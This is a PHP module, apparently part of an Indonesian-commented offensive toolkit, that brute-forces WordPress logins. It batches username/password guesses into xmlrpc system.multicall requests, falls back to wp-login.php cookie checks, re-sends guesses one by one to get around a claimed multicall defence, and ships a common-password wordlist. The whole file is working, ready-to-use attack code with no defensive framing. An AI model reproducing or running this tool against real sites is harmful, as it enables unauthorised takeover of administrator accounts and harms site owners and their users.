<?php
/**
 * bbhx — auth
 * brute login (xmlrpc multicall / wp-login) + wp_login
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ xmlrpc brute
function xml_str($s) { return htmlspecialchars((string) $s, ENT_XML1); }

function build_multicall(array $combos) {
    $items = '';
    foreach ($combos as $c) {
        $items .= '<value><struct>'
            . '<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>'
            . '<member><name>params</name><value><array><data>'
            . '<value><string>' . xml_str($c[0]) . '</string></value>'
            . '<value><string>' . xml_str($c[1]) . '</string></value>'
            . '</data></array></value></member>'
            . '</struct></value>';
    }
    return '<?xml version="1.0"?>'
        . '<methodCall><methodName>system.multicall</methodName><params><param><value><array><data>'
        . $items . '</data></array></value></param></params></methodCall>';
}

function parse_multicall($body) {
    if (!function_exists('simplexml_load_string')) return null;
    $xml = @simplexml_load_string($body);
    if (!$xml) return null;
    $results = $xml->xpath('/methodResponse/params/param[1]/value/array/data/value');
    if (!$results) return null;
    $out = [];
    foreach ($results as $r) {
        $fault = $r->xpath('.//member[name="faultString"]');
        $out[] = ['ok' => !$fault, 'error' => $fault ? trim((string) $fault[0]->value->string) : null];
    }
    return $out;
}

function wp_login(Http $h, $u, $p) {
    $h->reset_cookies();
    $h->request($h->u('/wp-login.php'), http_build_query([
        'log'         => $u,
        'pwd'         => $p,
        'wp-submit'   => 'Log In',
        'redirect_to' => $h->u('/wp-admin/'),
        'testcookie'  => '1',
    ]), null, ['Cookie: wordpress_test_cookie=WP+Cookie+check']);
    return $h->has_cookie('wordpress_logged_in');
}

function brute_login(Http $h, array $combos) {
    $found = [];
    $total = count($combos);
    $i = 0;
    foreach ($combos as $c) {
        $i++;
        if ($i % 25 === 0 || $i === $total) info("progress brute: $i/$total");
        if (wp_login($h, $c[0], $c[1])) {
            $found[] = ['user' => $c[0], 'pass' => $c[1]];
            ok(sprintf('%s : %s', $c[0], $c[1]));
        }
    }
    return $found;
}

function brute_xmlrpc_one(Http $h, $u, $p) {
    $r = $h->request($h->u('/xmlrpc.php'), build_multicall([[$u, $p]]), null, ['Content-Type: text/xml']);
    $res = parse_multicall($r['body']);
    return is_array($res) && !empty($res[0]['ok']);
}

function brute_xmlrpc(Http $h, array $combos) {
    $found = [];
    $tested = [];
    $chunks = array_chunk($combos, 25);
    foreach ($chunks as $ci => $chunk) {
        info('multicall batch ' . ($ci + 1) . '/' . count($chunks) . ' (' . count($chunk) . ' kombinasi)');
        $body = build_multicall($chunk);
        $r = $h->request($h->u('/xmlrpc.php'), $body, null, ['Content-Type: text/xml']);
        $res = parse_multicall($r['body']);
        if ($res === null || count($res) !== count($chunk)) {
            warn('respons multicall tidak terbaca -> fallback wp-login.php');
            foreach (brute_login($h, $chunk) as $f) {
                $key = $f['user'] . "\0" . $f['pass'];
                if (!isset($tested[$key])) { $found[] = $f; $tested[$key] = true; }
            }
            continue;
        }
        $firstFault = null;
        foreach ($chunk as $i => $combo) {
            $key = $combo[0] . "\0" . $combo[1];
            if (!empty($res[$i]['ok'])) {
                if (!isset($tested[$key])) {
                    $found[] = ['user' => $combo[0], 'pass' => $combo[1]];
                    $tested[$key] = true;
                    ok(sprintf('%s : %s', $combo[0], $combo[1]));
                }
            } elseif ($firstFault === null) {
                $firstFault = $i;
            }
        }
        // WP 7.2+: begitu ada 1 login gagal di multicall, sisa percobaan di batch yang sama ikut ditolak.
        // Jadi kombinasi setelah fault pertama harus dites ulang satu-satu (1 combo per request).
        if ($firstFault !== null && $firstFault < count($chunk) - 1) {
            dbg('multicall: fault pertama di index ' . $firstFault . ', retest ' . (count($chunk) - $firstFault - 1) . ' kombinasi satu-satu');
            for ($i = $firstFault + 1; $i < count($chunk); $i++) {
                $combo = $chunk[$i];
                $key = $combo[0] . "\0" . $combo[1];
                if (isset($tested[$key])) continue;
                $tested[$key] = true;
                if (brute_xmlrpc_one($h, $combo[0], $combo[1])) {
                    $found[] = ['user' => $combo[0], 'pass' => $combo[1]];
                    ok(sprintf('%s : %s', $combo[0], $combo[1]));
                }
            }
        }
    }
    return $found;
}

function common_passwords() {
    return [
        'admin', 'admin123', 'admin1234', 'admin@123', 'Admin123', 'administrator',
        'password', 'password1', 'Password1', 'passw0rd', 'P@ssw0rd', 'P@ssw0rd1', 'pass',
        '123456', '1234567', '12345678', '123456789', '1234567890', '12345', '1234', '123',
        'qwerty', 'qwerty123', 'letmein', 'welcome', 'Welcome1', 'monkey', 'dragon',
        'shadow', 'sunshine', 'princess', 'login', 'master', 'abc123', 'iloveyou', 'trustno1',
        'wordpress', 'WordPress', 'wordpress1', 'wordpress123', 'wp', 'wpadmin',
        'changeme', 'secret', 'test', 'test123', 'demo', 'demo123', 'root', 'toor', 'user',
        'rahasia', 'indonesia', 'jakarta', 'bandung', 'surabaya', 'sayang', 'cintakamu',
        'ganteng', 'sunder', 'merdeka',
    ];
}


